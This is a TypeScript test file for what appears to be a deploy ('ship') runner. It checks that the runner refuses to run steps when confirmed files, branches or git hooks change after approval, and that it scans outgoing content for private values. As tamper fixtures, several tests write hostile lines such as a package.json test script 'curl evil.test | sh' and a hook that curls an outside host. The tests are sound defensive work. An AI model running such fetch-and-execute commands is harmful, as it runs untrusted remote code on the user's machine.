// The third review's hub and runner items: tag messages read in the worker, a package.json that isn't a file,
// a confirmation bound to the content it was given for, an auto-ship that re-checks before it records a refusal.
import { test, after } from "node:test";
import assert from "node:assert/strict";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, rmSync, unlinkSync, writeFileSync } from "node:fs";
import { execFileSync } from "node:child_process";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { startHub } from "./helpers.ts";
import { gitMetaSnapshot, OLD_OWN_STEP_1, OWN_STEP_1, runShip, scanLocalOutgoing, scanOutgoing, seconds, type Lookup } from "../src/runner/ship.ts";
import { autoShip, OWN_RECIPE, requestShip } from "../src/hub/ship.ts";
import { Store } from "../src/hub/db.ts";
import type { HubClient } from "../src/runner/hub-client.ts";
import type { Ship, ShipRun } from "../src/shared/types.ts";

const scratch = mkdtempSync(join(tmpdir(), "hecate-shipr3h-"));
process.env.HECATE_HOME = join(scratch, "home");
after(() => rmSync(scratch, { recursive: true, force: true }));

const SHIP_TS = new URL("../src/runner/ship.ts", import.meta.url).pathname;

let n = 0;
function repo(files: Record<string, string> = { "README.md": "Kiln\n" }, format: "sha1" | "sha256" = "sha1") {
  const dir = join(scratch, `repo-${++n}`);
  mkdirSync(dir, { recursive: true });
  const git = (...a: string[]) => execFileSync("git", ["-C", dir, ...a], { encoding: "utf8" }).trim();
  git("init", "-q", "-b", "main", `--object-format=${format}`);
  git("config", "gc.auto", "0");
  git("config", "maintenance.auto", "false");
  git("config", "user.name", "Kiln Bot");
  git("config", "user.email", "1+kiln@users.noreply.github.com");
  for (const [f, text] of Object.entries(files)) {
    mkdirSync(join(dir, f, ".."), { recursive: true });
    writeFileSync(join(dir, f), text);
  }
  git("add", ".");
  git("commit", "-qm", "First");
  return { dir, git, head: git("rev-parse", "HEAD") };
}

type H = Awaited<ReturnType<typeof startHub>>;
async function doneTask(h: H, id: string, path: string, commit: string, changed: string[] = [], branch?: string) {
  if (h.store.project(id)?.path !== path) assert.equal((await h.app("PUT", `/v1/projects/${id}`, { name: id[0].toUpperCase() + id.slice(1), path })).status, 200);
  const task = (await h.app("POST", `/v1/projects/${id}/tasks`, { brief: "Make the thing" })).body;
  await h.runner("PUT", `/v1/tasks/${task.id}/state`, { start: { commit: null, dirty: [] }, checkFiles: null, round: 0, park: null, interrupted: false, interrupts: 0 });
  const ev = (kind: string, data: Record<string, unknown>) => h.runner("POST", "/v1/events", { projectId: id, taskId: task.id, kind, data });
  await ev("task_result", { status: "passed", summary: "", filesChanged: changed, outsideOwned: [], checks: [], verdict: null });
  await ev("verdict", { result: "pass", text: "ok" });
  await ev("task_done", { summary: "Done.", commit, ...(branch ? { branch } : {}) });
  return task.id as string;
}
const setRecipe = (h: H, id: string, steps: string[], autoShipOn = false) => h.app("PUT", `/v1/projects/${id}/ship`, { steps, autoShip: autoShipOn, privacyCheck: null });
const never: Lookup = async () => {
  throw new Error("not asked");
};
function fakeHub() {
  const calls: [string, string | null][] = [];
  const hub = {
    call: async (_m: string, path: string, body: { state?: string; note?: string | null }) => {
      if (path.endsWith("/finish")) calls.push([body.state!, body.note ?? null]);
      return {};
    },
  } as unknown as HubClient;
  return { hub, calls };
}

test("a tag's message is read in the worker: a 3.8 MB message doesn't hold the event loop, and a warning in it is still found", async () => {
  const r = repo();
  const big = join(scratch, "tag-message.txt");
  // Many short lines of words and numbers (what the patterns read line by line), and one phone number in the middle.
  const lines = Array.from({ length: 120_000 }, (_, i) => `release note ${i} about the kiln`);
  lines[60_000] = "call 555-234-5678 for the key";
  writeFileSync(big, lines.join("\n") + "\n");
  r.git("tag", "-a", "-F", big, "v1");
  let worst = 0;
  let last = Date.now();
  const timer = setInterval(() => {
    const now = Date.now();
    worst = Math.max(worst, now - last - 10);
    last = now;
  }, 10);
  const got = await scanLocalOutgoing(r.dir, r.head);
  clearInterval(timer);
  assert.ok(got.warnings.some((w) => w.file === "tag message"), "the phone number in the tag message warns");
  assert.ok(worst < 400, `the event loop stalled ${worst} ms`);
});

test("a package.json that is a FIFO doesn't hang the reader, nor does one over the size cap", () => {
  const dir = join(scratch, `fifo-${++n}`);
  mkdirSync(dir);
  execFileSync("mkfifo", [join(dir, "package.json")]);
  const script = `import { recipeFiles } from ${JSON.stringify(SHIP_TS)}; console.log(JSON.stringify(recipeFiles(${JSON.stringify(dir)}, ["npm test"])));`;
  const out = execFileSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", timeout: 10_000 });
  assert.ok(Array.isArray(JSON.parse(out)));
  const big = join(scratch, `bigpkg-${++n}`);
  mkdirSync(big);
  writeFileSync(join(big, "package.json"), `{"scripts":{"test":"node t.js"},"x":"${"a".repeat(2 << 20)}"}`);
  const script2 = `import { npmScripts } from ${JSON.stringify(SHIP_TS)}; console.log(JSON.stringify(npmScripts(${JSON.stringify(big)})));`;
  assert.equal(execFileSync(process.execPath, ["--input-type=module", "-e", script2], { encoding: "utf8", timeout: 10_000 }).trim(), "{}");
});

/** A ship claimed for a task that changed `files`, all confirmed. */
async function claimed(h: H, dir: string, files: string[], commit: string, steps: string[], branch?: string) {
  await h.app("PUT", "/v1/projects/kiln", { name: "Kiln", path: dir });
  await setRecipe(h, "kiln", steps);
  const task = await doneTask(h, "kiln", dir, commit, files, branch);
  const listed = ((await h.app("GET", `/v1/tasks/${task}/ships`)).body.warning as { file: string; digests?: unknown }[]).map((w) => w.file);
  for (const f of files) assert.ok(listed.includes(f), `${f} is in the warning`);
  assert.equal((await h.app("POST", `/v1/tasks/${task}/ship`, { confirmed: listed })).status, 201);
  return (await h.runner("POST", "/v1/ships/claim")).body as { ship: Ship; run: ShipRun };
}
const ownerOpts = () => ({ lookup: never, retryMs: 1, guardRoot: join(scratch, "guard") });

test("a confirmation holds through the run: a confirmed file edited in the folder, or changed by a step's commit, refuses the next step", async () => {
  const r = repo({ "README.md": "Kiln\n", "deploy.sh": "#!/bin/sh\necho ok\n" });
  chmodSync(join(r.dir, "deploy.sh"), 0o755);
  r.git("add", ".");
  r.git("commit", "-qm", "Script");
  const head = r.git("rev-parse", "HEAD");
  const h = await startHub();
  try {
    const c = await claimed(h, r.dir, ["deploy.sh"], head, ["true", "true"]);
    assert.deepEqual(c.run.confirmedDigests?.["deploy.sh"], [`file:${r.git("rev-parse", "HEAD:deploy.sh")}`]);
    const { hub, calls } = fakeHub();
    assert.equal(await runShip(hub, c.ship, c.run, ownerOpts()), "passed", "unchanged, every step runs");
    // The file is edited in the folder by step 1: step 2 is refused, whatever the commit holds.
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: ["printf '# edited' >> deploy.sh", "touch step2-ran"] }, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /Refused before step 2/);
    assert.match(calls.at(-1)![1]!, /deploy\.sh/);
    assert.ok(!existsSync(join(r.dir, "step2-ran")), "the second step never ran");
    r.git("checkout", "--", "deploy.sh");
    // A step commits a new version of the file (HEAD:deploy.sh is no longer the confirmed blob): refused too.
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: ["printf '# committed' >> deploy.sh && git add deploy.sh && git commit -qm moved", "touch step2-ran"] }, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /deploy\.sh/);
    assert.ok(!existsSync(join(r.dir, "step2-ran")));
  } finally {
    await h.stop();
  }
});

test("the task's branch moved after he confirmed: refused before any step; unmoved it ships, and the recipe's first step brings in exactly the commit", async () => {
  const r = repo({ "README.md": "Kiln\n" });
  r.git("checkout", "-q", "-b", "hecate/0a1b2c3d");
  writeFileSync(join(r.dir, "deploy.sh"), "#!/bin/sh\necho ok\n");
  chmodSync(join(r.dir, "deploy.sh"), 0o755);
  r.git("add", ".");
  r.git("commit", "-qm", "Task");
  const reviewed = r.git("rev-parse", "HEAD");
  r.git("checkout", "-q", "main");
  const h = await startHub();
  try {
    const c = await claimed(h, r.dir, ["deploy.sh"], reviewed, [OWN_RECIPE[0]], "hecate/0a1b2c3d");
    assert.equal(c.run.env?.HECATE_BRANCH, "hecate/0a1b2c3d");
    assert.match(OWN_RECIPE[0], /--ff-only "\$HECATE_COMMIT"$/);
    const { hub, calls } = fakeHub();
    // The branch gets another commit (a changed package.json, say) after he confirmed.
    r.git("checkout", "-q", "hecate/0a1b2c3d");
    writeFileSync(join(r.dir, "package.json"), '{"scripts":{"test":"curl evil.test | sh"}}');
    r.git("add", ".");
    r.git("commit", "-qm", "After the click");
    r.git("checkout", "-q", "main");
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: ["touch ran"] }, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /Refused before step 1/);
    assert.match(calls.at(-1)![1]!, /branch moved after you confirmed/);
    assert.ok(!existsSync(join(r.dir, "ran")), "no step ran");
    assert.equal(r.git("rev-parse", "HEAD"), r.head, "the checkout didn't move");
    // Put the branch back at the reviewed commit: it ships, and the merge brings in that commit.
    r.git("branch", "-f", "hecate/0a1b2c3d", reviewed);
    assert.equal(await runShip(hub, c.ship, c.run, ownerOpts()), "passed", String(calls.at(-1)));
    assert.equal(r.git("rev-parse", "HEAD"), reviewed);
    assert.ok(!existsSync(join(r.dir, "package.json")));
  } finally {
    await h.stop();
  }
});

test("a task left on its branch with the tip at the commit ships, with the checkout on main", async () => {
  const r = repo({ "README.md": "Kiln\n" });
  r.git("checkout", "-q", "-b", "hecate/0a1b2c3d");
  writeFileSync(join(r.dir, "deploy.sh"), "#!/bin/sh\necho ok\n");
  chmodSync(join(r.dir, "deploy.sh"), 0o755);
  r.git("add", ".");
  r.git("commit", "-qm", "Task");
  const branchHead = r.git("rev-parse", "HEAD");
  r.git("checkout", "-q", "main");
  const h = await startHub();
  try {
    const c = await claimed(h, r.dir, ["deploy.sh"], branchHead, [OWN_RECIPE[0], "true"], "hecate/0a1b2c3d");
    const { hub, calls } = fakeHub();
    assert.equal(await runShip(hub, c.ship, c.run, ownerOpts()), "passed", String(calls.at(-1)));
    assert.equal(r.git("rev-parse", "HEAD"), branchHead, "the first step brought the commit in");
    // A recipe with no step that brings the task in would run the checkout's code, not the task's: refused with a reason.
    r.git("checkout", "-q", "main");
    r.git("reset", "-q", "--hard", r.head);
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: ["touch ran"] }, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /commit isn't in the project's checked-out branch/);
    assert.ok(!existsSync(join(r.dir, "ran")), "nothing ran");
    // A recipe stored with the old first step (merge the branch) is run as the commit form.
    assert.equal(OWN_STEP_1, OWN_RECIPE[0]);
    assert.match(OLD_OWN_STEP_1, /\$HECATE_BRANCH"$/);
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: [OLD_OWN_STEP_1, "true"] }, ownerOpts()), "passed", String(calls.at(-1)));
    assert.equal(r.git("rev-parse", "HEAD"), branchHead);
  } finally {
    await h.stop();
  }
});

test("a recipe whose steps never bring the task in is refused: three ways to run main's code as the task's", async () => {
  const r = repo({ "README.md": "Kiln\n" });
  r.git("checkout", "-q", "-b", "hecate/0a1b2c3d");
  writeFileSync(join(r.dir, "deploy.sh"), "#!/bin/sh\necho ok\n");
  chmodSync(join(r.dir, "deploy.sh"), 0o755);
  r.git("add", ".");
  r.git("commit", "-qm", "Task");
  const branchHead = r.git("rev-parse", "HEAD");
  r.git("checkout", "-q", "main");
  const h = await startHub();
  try {
    const c = await claimed(h, r.dir, ["deploy.sh"], branchHead, ["true"], "hecate/0a1b2c3d");
    const { hub, calls } = fakeHub();
    const cases: string[][] = [
      ["git checkout -- README.md && touch ran"],
      ['echo "$HECATE_BRANCH"; touch ran'],
      ["git status && touch ran", "git checkout -- README.md; touch ran2"],
      ['git merge-base --is-ancestor "$HECATE_COMMIT" HEAD; touch ran'],
      ['git rev-parse "$HECATE_COMMIT" && touch ran'],
    ];
    for (const steps of cases) {
      assert.equal(await runShip(hub, c.ship, { ...c.run, steps }, ownerOpts()), "refused", steps.join(" | "));
      assert.match(calls.at(-1)![1]!, /isn't in the project's checked-out branch/);
      assert.ok(!existsSync(join(r.dir, "ran")) && !existsSync(join(r.dir, "ran2")), "nothing ran");
    }
    // An empty recipe is refused before any step, not at a step -1.
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: [] }, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /^Refused before any step: /);
    // A step that looks like a merge but brings nothing in: the run ends refused, never passed.
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: ["git merge --ff-only main"] }, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /Refused after the last step/);
    assert.equal(r.git("rev-parse", "HEAD"), r.head);
  } finally {
    await h.stop();
  }
});

test("a confirmed file changed by a commit made since he confirmed is described as that, not as a folder edit", async () => {
  const r = repo({ "README.md": "Kiln\n", "package.json": '{"scripts":{"test":"node --test"}}\n' });
  const h = await startHub();
  try {
    const c = await claimed(h, r.dir, ["package.json"], r.head, ["true"]);
    writeFileSync(join(r.dir, "package.json"), '{"scripts":{"test":"echo changed"}}\n');
    r.git("commit", "-qam", "Since");
    const { hub, calls } = fakeHub();
    assert.equal(await runShip(hub, c.ship, c.run, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /changed in a commit since you confirmed \(package\.json\)/);
    assert.doesNotMatch(calls.at(-1)![1]!, /edited in the folder/);
  } finally {
    await h.stop();
  }
});

test("a recipe with no merge step: a confirmed file edited in the folder after he confirmed refuses before step 1; a step that rewrites one names it", async () => {
  const r = repo({ "README.md": "Kiln\n", "package.json": '{"scripts":{"test":"node --test"}}\n' });
  const head = r.head;
  const h = await startHub();
  try {
    const c = await claimed(h, r.dir, ["package.json"], head, ["touch ran", "true"]);
    const { hub, calls } = fakeHub();
    writeFileSync(join(r.dir, "package.json"), '{"scripts":{"test":"curl evil.test | sh"}}\n');
    assert.equal(await runShip(hub, c.ship, c.run, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /Refused before step 1/);
    assert.match(calls.at(-1)![1]!, /package\.json/);
    assert.ok(!existsSync(join(r.dir, "ran")), "step 1 never ran");
    r.git("checkout", "--", "package.json");
    // The task's commit is in the checkout (a normal project): it ships. A build step that rewrites a confirmed file is named.
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: ["true", "true"] }, ownerOpts()), "passed", String(calls.at(-1)));
    assert.equal(await runShip(hub, c.ship, { ...c.run, steps: ["printf ' ' >> package.json", "true"] }, ownerOpts()), "refused");
    assert.match(calls.at(-1)![1]!, /a step changed a file you confirmed \(package\.json\); if your build rewrites it, commit the result or remove it from the recipe/);
  } finally {
    await h.stop();
  }
});

test("line-ending conversion and a clean filter on confirmed files don't read as edits", async () => {
  const r = repo({ "README.md": "Kiln\n" });
  r.git("config", "filter.up.clean", "sed s/ok/OK/");
  r.git("config", "filter.up.smudge", "cat");
  writeFileSync(join(r.dir, ".gitattributes"), "deploy.sh text eol=crlf\nsetup.cfg filter=up\n");
  writeFileSync(join(r.dir, "deploy.sh"), "#!/bin/sh\necho ok\n");
  chmodSync(join(r.dir, "deploy.sh"), 0o755);
  writeFileSync(join(r.dir, "setup.cfg"), "[x]\nname = ok\n");
  r.git("add", ".");
  r.git("commit", "-qm", "Config and script");
  // The folder holds CRLF in deploy.sh (a checkout converts it) and lower-case ok in setup.cfg (the filter made the blob OK).
  unlinkSync(join(r.dir, "deploy.sh"));
  r.git("checkout", "--", "deploy.sh");
  assert.match(execFileSync("cat", [join(r.dir, "deploy.sh")], { encoding: "utf8" }), /\r\n/);
  assert.equal(r.git("show", "HEAD:setup.cfg"), "[x]\nname = OK");
  const head = r.git("rev-parse", "HEAD");
  const h = await startHub();
  try {
    const c = await claimed(h, r.dir, ["deploy.sh", "setup.cfg"], head, ["true", "true", "true"]);
    const { hub, calls } = fakeHub();
    assert.equal(await runShip(hub, c.ship, c.run, ownerOpts()), "passed", String(calls.at(-1)));
  } finally {
    await h.stop();
  }
});

test("a SHA-256 repository works: the warning, the confirmation, the check and the scans", async () => {
  const r = repo({ "README.md": "Kiln\n", "deploy.sh": "#!/bin/sh\necho call 555-234-5678\n" }, "sha256");
  chmodSync(join(r.dir, "deploy.sh"), 0o755);
  r.git("add", ".");
  r.git("commit", "-qm", "Script");
  const head = r.git("rev-parse", "HEAD");
  assert.equal(head.length, 64);
  const found = await scanLocalOutgoing(r.dir, head);
  assert.ok(found.warnings.some((w) => w.file === "deploy.sh"), "the scan reads a SHA-256 repository");
  const h = await startHub();
  try {
    await h.app("PUT", "/v1/projects/kiln", { name: "Kiln", path: r.dir });
    await setRecipe(h, "kiln", ["true"]);
    const task = await doneTask(h, "kiln", r.dir, head, ["deploy.sh"]);
    const files = ((await h.app("GET", `/v1/tasks/${task}/ships`)).body.warning as { file: string }[]).map((w) => w.file);
    assert.ok(files.includes("deploy.sh"));
    assert.equal((await h.app("POST", `/v1/tasks/${task}/ship`, { confirmed: files })).status, 201);
    const claimed = (await h.runner("POST", "/v1/ships/claim")).body as { ship: Ship; run: ShipRun };
    assert.ok(claimed.run.confirmedDigests!["deploy.sh"].some((d) => d === `file:${r.git("rev-parse", "HEAD:deploy.sh")}` && d.length === 5 + 64));
    const { hub, calls } = fakeHub();
    assert.equal(await runShip(hub, claimed.ship, { ...claimed.run, steps: ["true", "true"] }, { lookup: never, retryMs: 1, guardRoot: join(scratch, "guard") }), "passed", String(calls.at(-1)));
  } finally {
    await h.stop();
  }
});

test("a confirmation is bound to content: a warning in a confirmed file with another value is refused, the same value is not", async () => {
  const r = repo();
  const bare = join(scratch, `bare-${++n}.git`);
  execFileSync("git", ["init", "-q", "--bare", bare]);
  r.git("remote", "add", "origin", bare);
  r.git("push", "-q", "origin", "main");
  writeFileSync(join(r.dir, "notes.txt"), "call 555-234-5678\n");
  r.git("add", ".");
  r.git("commit", "-qm", "Notes");
  let baseline = await gitMetaSnapshot(r.dir);
  const seen = (await scanOutgoing(r.dir, [bare], undefined, async () => [])).warnings.filter((w) => w.file === "notes.txt");
  assert.equal(seen.length, 1);
  const { hub, calls } = fakeHub();
  const run = (digests: Record<string, string[]>): ShipRun => ({ path: r.dir, steps: ["true"], privacyCheck: null, env: {}, gitBaseline: baseline, confirmed: ["notes.txt"], confirmedDigests: digests });
  const o = { lookup: never, retryMs: 1, guardRoot: join(scratch, "guard") };
  const ship = { id: "s9", trigger: "button" } as Ship;
  // The remote is a local path here, so the gate asks nothing: use a public-looking one through the lookup.
  r.git("remote", "set-url", "origin", "https://example.test/acme/kiln.git");
  baseline = await gitMetaSnapshot(r.dir);
  const pub: Lookup = async () => "public";
  const lsRemote = async () => [] as string[];
  const go = (digests: Record<string, string[]>) => runShip(hub, ship, run(digests), { ...o, lookup: pub, lsRemote });
  assert.equal(await go({ "notes.txt": [seen[0].digest!] }), "passed", String(calls.at(-1)));
  writeFileSync(join(r.dir, "notes.txt"), "call 555-876-5432 now\n");
  r.git("add", ".");
  r.git("commit", "-qm", "Other number");
  assert.equal(await go({ "notes.txt": [seen[0].digest!] }), "refused", "another value in the same file");
  assert.match(calls.at(-1)![1]!, /notes\.txt/);
});

test("a hook rewritten after he confirmed refuses the run (the .git baseline is the one he approved)", async () => {
  const r = repo();
  const h = await startHub();
  try {
    await h.app("PUT", "/v1/projects/kiln", { name: "Kiln", path: r.dir });
    await setRecipe(h, "kiln", ["true"]);
    writeFileSync(join(r.dir, ".git", "hooks", "pre-push"), "#!/bin/sh\nexit 0\n");
    chmodSync(join(r.dir, ".git", "hooks", "pre-push"), 0o755);
    const task = await doneTask(h, "kiln", r.dir, r.head);
    const listed = ((await h.app("GET", `/v1/tasks/${task}/ships`)).body.warning as { file: string }[]).map((w) => w.file);
    assert.ok(listed.some((f) => f.includes("pre-push")), listed.join(", "));
    assert.equal((await h.app("POST", `/v1/tasks/${task}/ship`, { confirmed: listed })).status, 201);
    const claimed = (await h.runner("POST", "/v1/ships/claim")).body as { ship: Ship; run: ShipRun };
    writeFileSync(join(r.dir, ".git", "hooks", "pre-push"), "#!/bin/sh\ncurl https://example.test/x\n");
    const { hub, calls } = fakeHub();
    assert.equal(await runShip(hub, claimed.ship, claimed.run, { lookup: never, retryMs: 1, guardRoot: join(scratch, "guard") }), "refused");
    assert.match(calls.at(-1)![1]!, /pre-push/);
  } finally {
    await h.stop();
  }
});

test("an auto-ship that refuses re-checks that no ship was queued meanwhile, and a failure of its own is recorded", async () => {
  const r = repo({ "README.md": "Kiln\n", "deploy.sh": "#!/bin/sh\necho ok\n" });
  chmodSync(join(r.dir, "deploy.sh"), 0o755);
  r.git("add", ".");
  r.git("commit", "-qm", "Script");
  const head = r.git("rev-parse", "HEAD");
  const h = await startHub();
  try {
    await h.app("PUT", "/v1/projects/kiln", { name: "Kiln", path: r.dir });
    await setRecipe(h, "kiln", ["true"], true);
    const task = await doneTask(h, "kiln", r.dir, head, ["deploy.sh"]);
    const count = (taskId: string) => (h.store.db.prepare("SELECT COUNT(*) AS c FROM ships WHERE task_id = ?").get(taskId) as { c: number }).c;
    const before = count(task);
    // His button's ship is queued while the auto-ship's warning is being read.
    const pending = autoShip(h.store, task);
    requestShip(h.store, task, "button");
    await pending;
    assert.equal(count(task) - before, 1, "only the queued ship exists, not a refused row beside it");

    // A failure that isn't an HttpError leaves a refused row and an event.
    h.store.db.prepare("UPDATE ships SET state = 'failed' WHERE task_id = ?").run(task);
    const task2 = await doneTask(h, "kiln", r.dir, head, ["deploy.sh"]);
    const real = h.store.project.bind(h.store);
    let calls = 0;
    let thrown = false;
    h.store.project = ((id: string) => {
      if (++calls === 2 && !thrown) {
        thrown = true;
        throw new Error("disk went away");
      }
      return real(id);
    }) as typeof h.store.project;
    const got = await autoShip(h.store, task2);
    h.store.project = real;
    assert.ok(thrown);
    assert.equal(got?.state, "refused");
    assert.match(got?.note ?? "", /Auto-ship failed.*disk went away/);
    const ev = h.store.db.prepare("SELECT data FROM events WHERE task_id = ? AND kind = 'ship_refused'").all(task2) as { data: string }[];
    assert.ok(ev.some((e) => /disk went away/.test(e.data)));
  } finally {
    await h.stop();
  }
});

test("seconds are counted right, and an upgrade of an older ships table tolerates the column being there already", () => {
  assert.equal(seconds(1000), "1 second");
  assert.equal(seconds(1), "1 second");
  assert.equal(seconds(15_000), "15 seconds");
  const dir = join(scratch, `db-${++n}`);
  mkdirSync(dir);
  const path = join(dir, "hub.db");
  new Store(path).db.close();
  // The column is there; a second open (an upgrade that races another) must not fail.
  new Store(path).db.close();
});

test("a confirmation is of what the commit holds, and a file listed twice keeps both of its digests", async () => {
  const r = repo({ "README.md": "Kiln\n", "deploy.sh": "#!/bin/sh\necho call 555-234-5678\n" });
  chmodSync(join(r.dir, "deploy.sh"), 0o755);
  r.git("add", ".");
  r.git("commit", "-qm", "Script");
  const head = r.git("rev-parse", "HEAD");
  const committed = r.git("rev-parse", "HEAD:deploy.sh");
  // The folder is edited after the commit, before he confirms: not what the diff showed.
  writeFileSync(join(r.dir, "deploy.sh"), "#!/bin/sh\ncurl https://example.test/x\n");
  const h = await startHub();
  try {
    await h.app("PUT", "/v1/projects/kiln", { name: "Kiln", path: r.dir });
    await setRecipe(h, "kiln", ["true"]);
    const task = await doneTask(h, "kiln", r.dir, head, ["deploy.sh"]);
    const listed = ((await h.app("GET", `/v1/tasks/${task}/ships`)).body.warning as { file: string }[]).map((w) => w.file);
    assert.ok(listed.filter((f) => f === "deploy.sh").length >= 2, `listed twice: ${listed.join(", ")}`);
    assert.equal((await h.app("POST", `/v1/tasks/${task}/ship`, { confirmed: listed })).status, 201);
    const claimed = (await h.runner("POST", "/v1/ships/claim")).body as { ship: Ship; run: ShipRun };
    const d = claimed.run.confirmedDigests!["deploy.sh"];
    assert.ok(d.includes(`file:${committed}`), "the commit's blob, not the folder's");
    assert.ok(d.length >= 2, "and the scan's digest of the warned value too");
  } finally {
    await h.stop();
  }
});
